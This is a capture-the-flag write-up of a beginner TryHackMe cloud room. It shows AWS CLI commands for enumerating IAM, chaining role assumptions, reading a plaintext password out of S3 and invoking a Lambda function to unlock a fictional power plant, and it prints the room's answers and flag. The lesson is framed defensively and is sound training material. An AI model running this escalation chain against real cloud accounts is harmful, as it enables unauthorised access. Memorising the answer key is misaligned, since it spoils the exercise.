# Day 23 — IAM Home Alone

**Event:** TryHackMe Advent of Cyber 2026
**Room:** IAM Home Alone
**Category:** Cloud Security — AWS IAM Enumeration & Privilege Escalation
**Difficulty:** Beginner
**Time:** ~30 min

## Learning Objectives

- Enumerate IAM users, policies, and roles from the AWS Console
- Understand what IAM role assumption ("Switch Role") does and perform it
- Read objects out of an S3 bucket
- Use the Lambda console Test feature to run a function

## The Story

Techo's location is confirmed: the **Wareville Power Plant**, his base of operations. But the plant's systems are in lockdown, and the controls live in an AWS cloud account — Techo locked McSkidy and Echo out. McSkidy remembers one thing: an old temp account of hers that Techo likely dismissed as a harmless service account and never revoked.

## Walkthrough

### Looking around — IAM users

Logging into the AWS Console with the temp account and opening **IAM → Users** shows the full account roster: **6 IAM users total**, including McSkidy's and Echo's own accounts — both locked out, with no policy attached and no group assigned.

```bash
$ ACCOUNT_ID=$(aws sts get-caller-identity --query Account --output text)
$ aws iam list-users
```

### Temporary permissions — finding the one usable permission

Opening the temp user's **Permissions** tab and expanding the attached lab policy reveals one real permission: `sts:AssumeRole`, scoped to a single role.

> **Theory — IAM user vs. role:** a user is an identity a real person signs into directly, with permissions attached directly or via group. A **role** is different — it has its own permissions but no password or login; instead, its *trust policy* lists exactly who is allowed to "become" it (a user, another role, or an AWS service). A role always has to be handed to you by something that trusts you.

Searching **IAM → Roles** for a name matching the policy entry finds **`PowerPlantAuditRole`**. Its **Trust relationships** tab confirms the temp user is a trusted entity.

```bash
$ aws iam list-roles --query "Roles[?starts_with(RoleName,'PowerPlant')].RoleName" --output table
$ aws iam get-role --role-name PowerPlantAuditRole
```

### Becoming the Auditor — Switch Role

**Switch Role** (console equivalent of `sts:AssumeRole`) temporarily swaps active permissions for a role's, without logging out — everything done next runs as that role until switching back or the session expires.

```bash
$ CREDS=$(aws sts assume-role \
      --role-arn arn:aws:iam::$ACCOUNT_ID:role/PowerPlantAuditRole \
      --role-session-name escalation \
      --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' \
      --output text)
$ export AWS_ACCESS_KEY_ID=$(echo $CREDS | awk '{print $1}')
$ export AWS_SECRET_ACCESS_KEY=$(echo $CREDS | awk '{print $2}')
$ export AWS_SESSION_TOKEN=$(echo $CREDS | awk '{print $3}')
```

### Into the vault — S3

As `PowerPlantAuditRole`, the account grants S3 read access to a single bucket (`wareville-powerplant-vault-<account_id>`), containing four files:

```
2026-07-28 06:01:57        149 ops-access.txt
2026-07-28 06:01:57         15 password.txt
2026-07-28 06:01:57        105 powerplant-status.txt
2026-07-28 06:01:57        119 techo-notes.txt
```

```bash
$ aws s3 cp s3://wareville-powerplant-vault-$ACCOUNT_ID/password.txt -
TechoWasHere99

$ aws s3 cp s3://wareville-powerplant-vault-$ACCOUNT_ID/ops-access.txt -
Ops role for PowerPlant systems: PowerPlantOpsRole
Assume it if you actually need to touch the controls.
```

Two finds: an **access code** (`TechoWasHere99`) and a **second role name** (`PowerPlantOpsRole`) — the role that can actually *do* something beyond auditing.

### Becoming Ops — second role hop

Checking the new role's attached policy shows Lambda permissions this time:

```json
{
    "Action": [
        "lambda:ListFunctions",
        "lambda:GetFunction",
        "lambda:GetFunctionConfiguration",
        "lambda:InvokeFunction"
    ],
    "Effect": "Allow",
    "Sid": "ViewAndInvokeLambda"
}
```

Switching role again (same assume-role pattern, now targeting `PowerPlantOpsRole`) grants the ability to invoke Lambda functions.

### Finding and running the control function

**AWS Lambda** runs code on demand with no server management required. The console's **Test** feature lets you invoke a function directly with custom input and inspect the output.

Opening the **`PowerPlantUnlock`** function and invoking it with an empty payload (`{}`) returns a denial:

```json
{
  "status": "ACCESS DENIED",
  "message": "Invalid or missing access code. PowerPlant systems remain locked.",
  "components": [
    "[ ] Reactor Core - LOCKED",
    "[ ] Cooling System - LOCKED",
    "[ ] Turbine Control - LOCKED",
    "[ ] Main Gate - LOCKED",
    "[ ] Security Doors - LOCKED"
  ]
}
```

Supplying the access code found in the vault:

```json
{
  "password": "TechoWasHere99"
}
```

```bash
$ aws lambda invoke \
      --function-name PowerPlantUnlock \
      --payload '{"password":"TechoWasHere99"}' \
      --cli-binary-format raw-in-base64-out \
      response.json && python3 -m json.tool response.json
```

Result:

```json
{
  "status": "ACCESS GRANTED",
  "components": [
    "Reactor Core - UNLOCKED",
    "Cooling System - UNLOCKED",
    "Turbine Control - UNLOCKED",
    "Main Gate - UNLOCKED",
    "Security Doors - UNLOCKED"
  ],
  "flag": "THM{th3_f1n4l_sh0wd0wn}"
}
```

Every system in the plant unlocks at once.

## Answers

| # | Question | Answer |
|---|---|---|
| 1 | How many IAM users are there in total? | **6** |
| 2 | Name of the first role found | `PowerPlantAuditRole` |
| 3 | Access code found inside the vault | `TechoWasHere99` |
| 4 | Name of the second role, found in the vault file | `PowerPlantOpsRole` |
| 5 | Flag returned once the Power Plant is unlocked | `THM{th3_f1n4l_sh0wd0wn}` |

## Key Takeaway

This room is a privilege-escalation chain built entirely out of *legitimate* AWS features, with no software vulnerability anywhere in it — the whole path (an overlooked temp account → a narrow `sts:AssumeRole` grant → an auditor role with just enough S3 read access → a secret stashed in plaintext in that bucket → a second, more powerful role named in that secret → Lambda invoke rights → a hardcoded password check inside the function itself) is a textbook lesson in how IAM misconfiguration and secret sprawl compound. Each individual step looks reasonable in isolation (an audit role *should* be read-only; a service role *should* be narrowly scoped), but stacked together they form a complete, traceable escalation path — exactly the kind of chain real cloud security reviews exist to catch before an attacker (or, here, the defenders) finds it first.
